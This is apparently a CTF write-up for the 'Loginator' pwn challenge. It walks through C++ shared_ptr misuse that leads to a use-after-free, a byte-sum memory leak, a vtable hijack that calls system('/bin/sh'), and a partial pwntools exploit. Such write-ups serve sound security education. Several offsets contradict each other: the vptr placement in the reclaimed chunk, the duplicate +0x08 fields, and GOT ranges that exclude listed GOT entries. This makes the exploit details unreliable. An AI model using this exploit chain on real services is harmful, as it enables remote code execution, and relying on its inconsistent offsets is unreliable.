# Loginator — CTFZone 2024 Quals (pwn, 500 pts)

> "If you use newest c++ standart, you will be safe, is't it?"

A sarcastic hint: the binary uses modern C++ (`std::shared_ptr`, `std::map`,
`std::vector`, virtual functions) but misuses smart pointers in a way that
**creates two independent control blocks for the same object**. Combined with a
no-op `logout_user` and a hash function that is a plain character sum, this yields
a clean **use-after-free / dangling `shared_ptr`** primitive that can be turned
into a vtable hijack and full RIP control.

The challenge has no public writeup; this guide reconstructs the full exploit
path from the supplied sources (`loginator.cpp`, `loginator.h`, `main.cpp`) and
the shipped `loginator` ELF.

---

## 1. Challenge overview

| Item | Value |
|------|-------|
| Competition | CTFZone 2024 Quals (BI.ZONE) |
| Category | pwn |
| Points | 500 |
| Protocol / port | `tcp` / `15557` |
| Connect | `nc target 15557` |
| Container | `ubuntu:24.04` (glibc 2.39) |
| Flag location | `/flag` (chmod 444, see `Dockerfile`) |
| Sources | `loginator.cpp`, `loginator.h`, `main.cpp`, `loginator` (ELF) |

The service is a tiny "loginator": register users, log in, post/read notes.
`User` is an abstract base with two concrete subclasses, `DefaultUser` and
`Admin`, that differ only in how they treat `privileged` notes (Admin reads all,
DefaultUser reads only non-privileged). No `Admin` instance is ever created by
`main`, and the flag lives in `/flag` — i.e. the goal is **arbitrary code
execution / shell**, then `cat /flag`.

### Menu layout (see `main.cpp`)

```
main_menu:  1=register, 2=login, 3=exit
user_menu:  0=print_id, 1=post_note, 2=read_notes, 3=logout, 4=delete_account
```

---

## 2. Binary protections & key addresses

Recover with `checksec` / `readelf`. The binary is the shipped `loginator`
(NOT PIE, partial RELRO, NX, canary, dynamically linked against libstdc++/libc):

```
Arch:     amd64
RELRO:    Partial RELRO   (no DT_BIND_NOW → GOT is writable)
Stack:    Canary found    (__stack_chk_fail imported)
NX:       Enabled         (GNU_STACK = RW, no R|X)
PIE:      No              (e_type = ET_EXEC, fixed load address 0x400000)
LINK:     dynamic         (libc / libstdc++ loaded at runtime → ASLR)
```

Because PIE is off, every address inside the binary is fixed; only libc / stack
/ heap are randomised. That is the cornerstone of the exploit: **vtables, GOT,
PLT, `std::cout`, string literals all live at known addresses.**

### 2.1 Fixed addresses you will need (extracted from the shipped ELF)

```
Entry / _start                 0x402330
main                           0x402a3e

Loginator::make_hash           0x404b3e
Loginator::reg                  0x404bea
Loginator::login_user           0x404cb8
Loginator::delete_account       0x404e5c
Loginator::logout_user          0x404e86   (EMPTY — see bug #3)
Loginator::find_user            0x404e9a
Loginator::find_logged_user     0x404f4c
Loginator::dcheck               0x405006   (dead code, never called)

User::User(name,password)       0x404438
User::get_name                  0x404406   (NON-virtual — important)
Admin::post_note                0x404508
Admin::read_notes               0x404612
Admin::print_id                 0x4047c4
DefaultUser::post_note          0x40481e
DefaultUser::read_notes         0x404982
DefaultUser::print_id           0x404928

DefaultUser ctor (make_shared)  0x405310

Vtables (.data.rel.ro, FIXED):
  _ZTV4User                     0x40fcd0   (abstract: slots are 0)
  _ZTV5Admin                    0x40fc98
  _ZTV11DefaultUser             0x40fc60
  → the in-object vptr points at vtable+0x10:
      DefaultUser vptr = 0x40fc70
      Admin       vptr = 0x40fca8

PLT / GOT (resolved lazily):
  memcpy            @GOT 0x410048  PLT 0x402240
  strcmp            @GOT 0x410098  PLT 0x4022e0
  operator new  (_Znwm)   @GOT 0x410068  PLT 0x402280
  operator delete(_ZdlPv) @GOT 0x410058  PLT 0x402260
  cout << (const char*)   @GOT 0x410060  PLT 0x402270   (symbol _ZStlsISt11char_traitsIcEERSt13basic_ostreamIcT_ES5_PKc)
  cout << (std::string)   @GOT 0x410050  PLT 0x402250
  cout << (ulong)         @GOT 0x410008  PLT 0x4021c0    (_ZNSolsEm)
  cin  >> (int)           @GOT 0x410030  PLT 0x402210
  cin  >> (std::string)   @GOT 0x410090  PLT 0x4022d0
  __stack_chk_fail        @GOT 0x410080  PLT 0x4022b0

std::cout   0x410140   (bss)
std::cin    0x410260   (bss)
.data.rel.ro 0x40fbf0 .. 0x40fde8   (vtables + type_info, read-only after reloc)
GOT.PLT      0x40ffe8 .. 0x410060
```

### 2.2 Vtable slot layout (Itanium ABI)

For `User` the virtuals, in declaration order, are:

```
vptr +0x00  complete  destructor   (~User)            # slot 0
vptr +0x08  deleting  destructor   (#0/~User)         # slot 1
vptr +0x10  post_note  (std::string&)                  # slot 2
vptr +0x18  read_notes (Loginator&, std::string&)      # slot 3
vptr +0x20  print_id   (uint64_t&)                     # slot 4
```

So `usr->post_note(t)`  ⇒ `call [vptr+0x10]`  with `rdi = this = usr`
   `usr->read_notes(l,n)` ⇒ `call [vptr+0x18]` with `rdi = this, rsi = &log, rdx = &name`
   `usr->print_id(id)`    ⇒ `call [vptr+0x20]` with `rdi = this, rsi = &id`
   `delete usr` (dtor)    ⇒ `call [vptr+0x00]` / `+0x08`

`User::get_name()` is **NOT virtual** → `usr->get_name()` is a *direct* call
into `0x404406` that simply returns a copy of `this->name`. This is critical:
it means we can read `this->name` from a reclaimed buffer **without** triggering
a vtable dereference.

### 2.3 Object layout of `DefaultUser` (x86-64 libstdc++)

```
offset  field                       size
+0x00   vptr (DefaultUser)          8
+0x08   std::vector<Note> notes     24   (begin, end, end_of_storage)
+0x20   std::string name           32   (data ptr, length, {capacity|local[16]})
+0x40   std::string password       32
total = 0x60 (96) bytes
```

`std::string` is the libstdc++ SSO layout: 32 bytes, SSO threshold 15 chars.
A `Note` is `{ std::string note; bool privileged; }` → ~40 bytes with padding.

`make_shared<DefaultUser>` allocates **one** block containing both the control
block (`_Sp_counted_ptr_inplace`: refcount + weak count + allocator + the
`DefaultUser` via `__aligned_buffer`) **and** the `DefaultUser` object. In
practice the malloc chunk is **≈ 0x80 (128) bytes** of user data (16-byte
control block prefix + 96-byte `DefaultUser` + alignment). Confirm with
`pwndbg`/`heap` at runtime — the exact chunk size matters for the reclaim step.

---

## 3. Source review — the bugs

### Bug #1 — `std::shared_ptr<User>(raw_ptr)` creates a SECOND control block

`Loginator::login_user` (`loginator.cpp:79`):

```cpp
int Loginator::login_user(std::string& name, std::string& password) {
  uint64_t hash = Loginator::make_hash(name);
  if (logged_users.find(hash) != logged_users.end()) return 0;
  std::shared_ptr<User> user = std::shared_ptr<User>(find_user(hash).get()); // ← BUG
  if (user == nullptr) return -1;
  logged_users[hash] = user;
  return 0;
}
```

`find_user(hash)` returns the *original* `shared_ptr<User>` stored in
`users[hash]` (its control block was created by `make_shared` in `reg`).
`.get()` extracts the raw `User*`, then the constructor
`shared_ptr<User>(Y*)` allocates a **brand-new, independent control block** for
that pointer. Now the same `User*` is owned by **two unrelated control blocks**:

* `users[hash]`      → control block CB1 (from `make_shared`)
* `logged_users[hash]` → control block CB2 (from the raw-pointer ctor)

Each control block has its own refcount starting at 1; neither knows about the
other. When either refcount hits 0, the object is destroyed — but the *other*
control block still holds a (now dangling) `User*`. This is the classic
"shared_ptr from raw pointer" antipattern (see cppreference `shared_ptr` notes
and `std::shared_ptr<U>( U* )`).

### Bug #2 — `delete_account` only erases `users`, not `logged_users`

```cpp
void Loginator::delete_account(uint64_t id) { users.erase(id); };
```

Erasing `users[id]` drops CB1's refcount to 0 → CB1 destroys the `User` object
(its destructor runs, then the make_shared block is freed). But `logged_users`
still contains CB2, whose stored pointer now references freed memory. Any code
that holds a copy of `logged_users[id]` (e.g. `user_func`'s `usr` parameter)
keeps a **dangling `shared_ptr`** with refcount ≥ 1, so CB2 is never destroyed
and the dangling pointer persists.

### Bug #3 — `logout_user` is empty

```cpp
void Loginator::logout_user(uint64_t id) { };
```

Logged-in entries are **never removed** during a session, so `logged_users[hash]`
(CB2) survives until the `Loginator` itself is destroyed at program exit. This
is what makes the dangling pointer *stable* and reusable.

### Bug #4 — `user_func` stays in the loop after `delete_account`

```cpp
case 4: { // delete_account
  std::string namex = usr->get_name();          // works (get_name non-virtual)
  log.delete_account(Loginator::make_hash(namex));
} break;                                        // ← loop continues, usr now dangles
```

`case 4` does **not** return; the while-loop keeps running with `usr` pointing
at freed memory. Every subsequent `usr->post_note`, `usr->read_notes`,
`usr->print_id` is a virtual dispatch on a dangling pointer.

### Bug #5 — `make_hash` is a trivial character sum (collision-friendly)

```cpp
uint64_t Loginator::make_hash(std::string& name) {
  uint64_t hash = 0;
  for (auto i : name) hash += i;
  return hash;
}
```

`make_hash("ab") == make_hash("ba") == 195`. We can register two *different*
names that map to the same `users`/`logged_users` bucket. The `std::map` keyed
by `hash` cannot tell them apart, so `delete_account(hash)` and `find_user(hash)`
both operate on the bucket, not the original name.

### Bug #6 — password is never checked

`login_user` ignores the password entirely — any registered name can be
"logged in" with any string. (Convenience, not the core bug.)

---

## 4. The primitive: stable dangling `shared_ptr`

Putting bugs #1–#4 together:

1. `reg("ab")`  → `users[195] = shared_ptr(CB1)` owning a fresh `DefaultUser` U.
2. `login("ab")` → `logged_users[195] = shared_ptr(CB2)` built from `U.get()`.
   `user_func` is entered with `usr` = a copy of CB2 (CB2 refcount = 2:
   `logged_users` + `usr`).
3. In `user_func`, `case 4` (delete_account): `users.erase(195)` ⇒ CB1 refcount
   1 → 0 ⇒ `U` is destroyed and its make_shared chunk is freed.
   `usr` (and `logged_users[195]`) still hold CB2, whose pointer now dangles
   to freed memory.
4. `case 3` (logout) is a no-op that **returns** to `main_menu`. CB2 (refcount
   back to 1, only `logged_users`) keeps the dangling pointer alive.

We may now freely `register` / `login` other users, post notes, etc. — every
allocation of the right size can reclaim U's freed chunk. Then `login("ab")`
again: `login_user` sees `logged_users.find(195) != end()`, returns 0 (treated
as success), and `main` re-enters `user_func` with
`find_logged_user(195)` = **CB2** — i.e. a brand-new `user_func` whose `usr`
points at **whatever now lives in U's old chunk**.

### 4.1 Why the dangling dispatch does not crash immediately

`make_shared` packs the control block *before* the `DefaultUser`. When the
chunk is freed and goes into a tcache bin (glibc 2.39), the allocator only
writes the (safe-linked) `fd` and the tcache `key` into the **first 16 bytes of
the user data** — i.e. into the *control-block prefix*, **not** into the
`DefaultUser` sub-object that starts at offset +0x10. Consequently the `vptr`
(at `usr+0x00` = chunk_user_data+0x10), the `notes` vector and the `name`/
`password` fields of the destroyed `DefaultUser` are still physically present
after the free. Virtual dispatch therefore reads a *valid* `vptr` and "just
works" — until we overwrite it.

This is the whole game: keep CB2 dangling, **reclaim** U's chunk with bytes we
control, and the next `usr->virtual()` reads our faked `vptr`.

---

## 5. Reclaiming the freed chunk with controlled content

Two clean ways to land attacker-controlled bytes on U's chunk:

### Option A — a long `std::string` buffer from `post_note`

`DefaultUser::post_note(text)` (`loginator.cpp:38`) does:

```cpp
Note nt;
nt.privileged = false;
std::cout << text.size() << "\n";
nt.note.reserve(text.size());
nt.note = text;                 // allocates a heap buffer when text.size() > 15
this->notes.push_back(nt);      // copies nt into this->notes
```

When `text.size() > 15` the assignment `nt.note = text` allocates a `char`
buffer of length `text.size()+1` on the heap and **copies our input bytes into
it**. `push_back` then copies the `Note` into `this->notes` (a separate
allocation), but the **note's own string buffer** is the allocation we care
about: pick `len` so that `len+1` rounds up to the *same malloc chunk size* as
U's make_shared block (≈ 0x80/128). glibc will hand it straight back from the
tcache, so **U's old memory now holds our `text` verbatim**, byte-for-byte,
including the `vptr` slot at `usr+0x00`.

Repeat the reclaim as many times as needed by posting through a *different*
valid user (e.g. one registered with a non-colliding name): each new long note
whose buffer size matches re-fills U's chunk with fresh controlled bytes.

> Size determination: in `gdb`, `heap` / `bins` after step 3 of §4 to read the
> tcache index of U's chunk. Then iterate `len ∈ {0x60..0x78}` until
> `pwndbg> tls` / `tcache` shows the slot drained and a heap chunk of that size
> overlaps U. The exact length is libc-build-dependent; on the Ubuntu 24.04
> image shipped in the Dockerfile the matching `len` is typically ≈ 0x70.

### Option B — a second `make_shared<DefaultUser>` (colliding name)

`reg("ba")` (same hash 195) calls `make_shared<DefaultUser>("ba", pw)` which
requests the *same* size class as U → reuses U's freed chunk. The new
`DefaultUser`'s constructor writes a **valid `vptr` (0x40fc70)** and copies
`name`/`password` into the SSO buffers. So this gives a **valid** `DefaultUser`
at U's address (no vtable tampering), which we can use to leak or to chain a
second free. Useful for setting up a clean round-trip, less useful for the
final vtable hijack because we do not control the `vptr`.

### Option C — abusing the `notes` vector for an arbitrary write

If `usr` already points at a reclaimed buffer (Option A) we fully control the
`notes` vector fields too. `post_note` ends with `this->notes.push_back(nt)`.
If we set `notes.begin` to an arbitrary address `A`, `notes.size = 0`,
`notes.end_of_storage > A+sizeof(Note)`, then `push_back` will
copy-construct a `Note` (a `std::string` + a `bool`) at address `A`. That is a
(weakly) constrained **arbitrary write** of a `std::string` object — handy for
GOT overwrites once a libc address is known.

---

## 6. Getting a libc leak

`user_func` only ever prints two dynamic values:

* `case 1` (`post_note`) prints `text.size()` — useless (our own input length).
* `case 0` (`print_id`) prints `id = make_hash(usr->get_name())`, i.e. the
  **byte-sum** of `usr->get_name()`. Because `get_name` is **non-virtual** it
  works on the reclaimed buffer even before we touch the `vptr`.

So a single `print_id` call yields the **sum of the bytes** of whatever
`std::string` we plant at `usr->name` (offset `+0x20`). Point `name.data` at a
GOT entry (fixed address) and you can extract a libc address **one byte at a
time**:

```
round k (k = 1..8):
  re-reclaim U's chunk with a buffer where
      name.data  = GOT_entry        (e.g. 0x410098 = strcmp@GOT)
      name.size  = k
      name.cap   = 0x10            (≥ k, local/allocated flag consistent)
      vptr       = 0x40fc70        (real DefaultUser vtable → dispatch works)
  login("ab") again → user_func with usr = our buffer
  case 0: prints S_k = sum of the first k bytes of the resolved GOT entry
  byte_k = S_k - S_{***REDACTED***}      (S_0 = 0)
```

After 8 rounds you have all 8 bytes of, say, `strcmp@libc`. Subtract the known
`strcmp` offset in the Ubuntu 24.04 glibc 2.39 to recover `libc_base`.

> A faster variant: pick a GOT slot whose first 6 bytes already pin the libc
> base (libc addresses are `0x7f??????????`, the top two bytes are `0x00 0x7f`
> — known — so you only need 6 byte-extractions, not 8). With `strcmp` at a
> fixed libc offset you get `libc_base = strcmp_addr - off_strcmp`.

> Alternative leak (single-shot, slightly less reliable): after free, steer
> U's chunk into the **unsorted bin** instead of tcache (fill the tcache bin
> for that size first by freeing 7+ same-size chunks). Then the chunk's first
> 16 bytes (which sit in the *control-block prefix*, not in the `DefaultUser`
> sub-object) hold a `main_arena` pointer. Plant `name.data` at `usr-0x10`
> (i.e. `&chunk_user_data`, the fd field) with `name.size=6` and read it with
> one `print_id`. This gives a libc pointer in one shot because `main_arena`
> lives inside `libc`.

---

## 7. From leak to shell

With `libc_base` known (`system = libc_base + off_system`,
`/bin/sh` string = `libc_base + off_binsh`, or any one-gadget), do **one final
reclaim** (§5 Option A) of U's chunk with a buffer laid out as:

```
+0x00  vptr         = address_of_fake_vtable
+0x08  notes.begin  = 0
+0x08  notes.end    = 0          (so post_note would realloc, harmless)
+0x10  notes.cap    = 0
+0x20  name:        "/bin/sh\x00"  (so rdi = this = &"/bin/sh" when we hijack)
... rest: pad
+0xNN  fake_vtable: { dtor, dtor, post_note, read_notes, print_id }
                    where the slot we will trigger = system
```

Trigger `case 0` (`print_id`), `case 1` (`post_note`), or `case 2`
(`read_notes`) — whichever virtual slot you pointed at `system`. The virtual
dispatch is `call [vptr + slot]` with `rdi = this = usr = &"/bin/sh"`, so
`system("/bin/sh")` runs and you get a shell. (Pick `print_id`'s slot
`[vptr+0x20]` and set that pointer to `system`.)

**Fake vtable can live inside the reclaimed buffer itself** if you already have
a heap leak (point `vptr` at `&buffer + offset_of_fake_vtable`). If you only
have a libc leak, point `vptr` at a fixed binary address whose +0x20 qword
equals `system` — but that does not exist, so in practice you need **both a
heap leak and a libc leak** (heap leak comes for free in the byte-extraction
rounds: point `name.data` at `usr` itself or at a tcache `fd` to recover a
heap address first).

### One-gadget shortcut

If a one-gadget is available in the Ubuntu 24.04 libc that only needs
`[rsp+...]` or `rsp+0x..` aligned, you can skip the `"/bin/sh"` setup and just
place the one-gadget address in the triggered slot. Verify constraints with
`one_gadget libc.so.6`.

### GOT-overwrite alternative

If you have the arbitrary-write variant (§5 Option C) working, overwrite e.g.
`__stack_chk_fail@GOT` (0x410080) or `strcmp@GOT` (0x410098) with `system`,
then trigger that PLT entry with `rdi = &"/bin/sh"`. `strcmp` is called by
`std::map` operations; arranging `rdi = &"/bin/sh"` at the call site is fiddly,
so the vtable-hijack route above is preferred.

---

## 8. End-to-end exploitation recipe (cheat-sheet)

```
# setup
0.  checksec loginator; load in pwndbg; note vptr=0x40fc70, cout=0x410140, GOT
    range 0x410000-0x4100c8.

# trigger the dangling shared_ptr (bug #1+#2+#4)
1.  register user "ab"          (hash 195; CB1 created)
2.  login  "ab"                 (CB2 created; user_func entered; usr=CB2 copy)
3.  user_func → case 4           (delete_account frees U; CB2 dangles)
4.  user_func → case 3           (logout no-op, return to main; CB2 stays)

# (optional) heap leak + libc leak via print_id byte extraction
5.  repeat for k=1..8:
      a. register a throwaway user "XX" + password of length len=chunk_size-1
         (or just post a long note via an already-logged-in user) so that a
         string buffer of size = U's chunk reclaims U's memory with our layout:
            vptr       = 0x40fc70           (real DefaultUser vtable)
            name.data  = GOT_entry (e.g. 0x410098 for strcmp)
            name.size  = k
            name.cap   = 0x10
      b. login "ab" → login_user returns 0, user_func re-entered with usr=CB2
         pointing at our controlled buffer
      c. case 0 → prints S_k ; byte_k = S_k - S_{***REDACTED***}
      d. case 3 → back to main
6.  reconstruct strcmp_addr; libc_base = strcmp_addr - off_strcmp

# (optional) heap leak the same way (point name.data at &usr or a tcache fd)

# final hijack
7.  re-reclaim U with:
      vptr   = &fake_vtable   (a heap address you control, or inside the buffer)
      name   = "/bin/sh\x00"...
      fake_vtable[print_id slot (+0x20)] = system
8.  login "ab" → user_func, case 0 → system("/bin/sh") → shell
9.  cat /flag
```

The flag format for CTFZone is `CTFZone{***REDACTED***}`. Submit the obtained value (the
actual flag value is intentionally redacted in this guide — read it live from
`/flag` inside the spawned shell).

---

## 9. Skeleton pwntools exploit

Adapt sizes/offsets after a single `gdb` run against the shipped binary.
The structure below mirrors §6–§8.

```python
from pwn import *
context.binary = elf = ELF('./loginator')
libc = ELF('/lib/x86_64-linux-gnu/libc.so.6')   # from ubuntu:24.04 image

HOST, PORT = 'target', 15557
io = remote(HOST, PORT)

def reg(name, pw):
    io.sendlineafter(b'>>\n', b'1')
    io.sendlineafter(b'name: \n', name)
    io.sendlineafter(b'pass: \n', pw)

def login(name, pw):
    io.sendlineafter(b'>>\n', b'2')
    io.sendlineafter(b'name: \n', name)
    io.sendlineafter(b'pass: \n', pw)

def u_print_id():
    io.sendlineafter(b'>>\n', b'0')
    io.recvuntil(b'User id is: ')
    return int(io.recvline().strip())

def u_post(text):
    io.sendlineafter(b'>>\n', b'1')
    io.sendlineafter(b'post: \n', text)

def u_logout():
    io.sendlineafter(b'>>\n', b'3')           # no-op, returns to main

def u_delete():
    io.sendlineafter(b'>>\n', b'4')           # frees U; usr dangles

# ---- 1. trigger dangling CB2 ----
reg(b'ab', b'x')              # hash 195
login(b'ab', b'x')            # user_func #1, usr = CB2
u_delete()                    # U freed
u_logout()                    # back to main; CB2 still in logged_users

# ---- 2. byte-by-byte libc leak via print_id ----
# Determine UCHUNK empirically: in pwndbg, after u_delete(), run `bins`
# and read the tcache index that holds the make_shared chunk (≈0x80).
UCHUNK = 0x80                 # bytes; adjust to the value you measured
VPR_DEF = 0x40fc70            # real DefaultUser vptr
GOT_STRCMP = 0x410098

prev = 0
addr_bytes = bytearray(8)
for k in range(1, 9):
    layout  = p64(VPR_DEF)                  # vptr (offset +0x00)
    layout += p64(0) + p64(0) + p64(0)      # notes vector begin/end/cap (+0x08)
    # name std::string at +0x20: data ptr, length, capacity
    layout += p64(GOT_STRCMP) + p64(k) + p64(0x10)
    layout  = layout.ljust(UCHUNK - 1, b'A')   # pad to the matching size
    # Reclaim U's chunk by posting this as a note through any other valid user:
    reg(b'cd', b'y')          # different hash (0x63+0x64), fresh user
    login(b'cd', b'y')
    u_post(layout)            # the note's string buffer lands on U's chunk
    u_logout()
    # Now re-enter the dangling CB2:
    login(b'ab', b'whatever')# login_user returns 0; user_func re-entered with usr=CB2
    Sk = u_print_id()         # sum of first k bytes of strcmp@libc
    addr_bytes[k-1] = (Sk - prev) & 0xff
    prev = Sk
    u_logout()

strcmp_addr = u64(bytes(addr_bytes))
libc.address = strcmp_addr - libc.sym['strcmp']
log.info(f'libc base = {hex(libc.address)}')
system = libc.sym['system']
binsh  = next(libc.search(b'/bin/sh\x00'))

# ---- 3. final vtable hijack → system("/bin/sh") ----
# Reclaim U once more with: vptr → fake vtable inside the buffer itself,
# name = "/bin/sh\x00", fake_vtable[print_id slot +0x20] = system.
# You need a heap address for the buffer — obtain it the same way as the libc
# leak (point name.data at &usr during a prior round, or read the tcache fd).
# Pseudocode:
#   buf_addr = <heap address recovered in a leak round>
#   fake_vtable_off = 0x40
#   vptr = buf_addr + fake_vtable_off
#   layout  = p64(vptr) + p64(0)*3
#   layout += b'/bin/sh\x00' + p64(0) + p64(0x10)        # name = "/bin/sh"
#   layout += p64(0)*4                                    # password padding
#   layout  = layout.ljust(fake_vtable_off, b'\x00')
#   layout += p64(0)*2                                    # dtor slots
#   layout += p64(0)*2                                    # post_note/read_notes
#   layout += p64(system)                                 # print_id slot → system
#   ...post as a note, login("ab"), case 0 → system("/bin/sh")

io.interactive()
# then: cat /flag
```

> The skeleton above is intentionally pseudo-coded in its final third because
> the exact heap address of the reclaimed buffer (needed to make `vptr` point
> back *into* the buffer) must be measured live; the leak loop in step 2 shows
> the technique — reuse the same loop with `name.data = &usr` to dump heap
> bytes first. Once you have both leaks the last reclaim is mechanical.

---

## 10. Pitfalls / glibc 2.39 notes

* **Safe-linking**: tcache `fd` values are XOR-mangled with
  `chunk_addr >> 12`. This complicates *tcache poisoning* attacks but does **not**
  affect this exploit — we never forge a tcache `fd`; we only let the allocator
  reuse a freshly-freed chunk of the matching size, which is unaffected by
  safe-linking.
* **tcache key / double-free guard**: irrelevant here; we do not double-free
  the same chunk in the same bin. The "double free" of the `User` object only
  happens at program exit (CB2 destruction) and is not the exploitation path.
* **tcache count (7)**: if you prefer the unsorted-bin single-shot leak
  (§6 alternative), fill the tcache bin with 7 same-size chunks first so the
  8th free lands in the unsorted bin and gets a libc `main_arena` pointer.
* **`make_hash` is non-unique but the `std::map` uses the hash as key**, so two
  colliding names share *one* `users`/`logged_users` slot — that is exactly why
  `delete_account(hash)` and `login(name)` with a colliding name both hit the
  same dangling CB2.

---

## 11. TL;DR

* The bug is `std::shared_ptr<User>(find_user(h).get())` in `login_user`
  (second control block) plus empty `logout_user` plus non-returning
  `delete_account` in `user_func` ⇒ stable dangling `shared_ptr` (CB2) kept in
  `logged_users`.
* `make_hash` is a char-sum ⇒ trivial name collisions to address the same
  bucket.
* The dangling pointer can be **reclaimed** by a long `std::string` buffer from
  `post_note`; the `DefaultUser` sub-object survives the free intact (only the
  control-block prefix is clobbered by tcache), so virtual dispatch still works
  until we overwrite the `vptr`.
* `User::get_name` is **non-virtual**, so `case 0` (`print_id`) can be abused to
  exfiltrate arbitrary memory **one byte at a time** as the byte-sum
  `make_hash(name)` — use it to leak a libc address (and a heap address).
* With libc known, re-reclaim once more with `vptr → fake vtable` whose
  `print_id` slot holds `system`, and `name = "/bin/sh\x00"`; `usr->print_id()`
  ⇒ `system("/bin/sh")` ⇒ shell ⇒ `cat /flag`.

Flag (live, redacted): `***REDACTED***` — read from `/flag` after spawning the shell.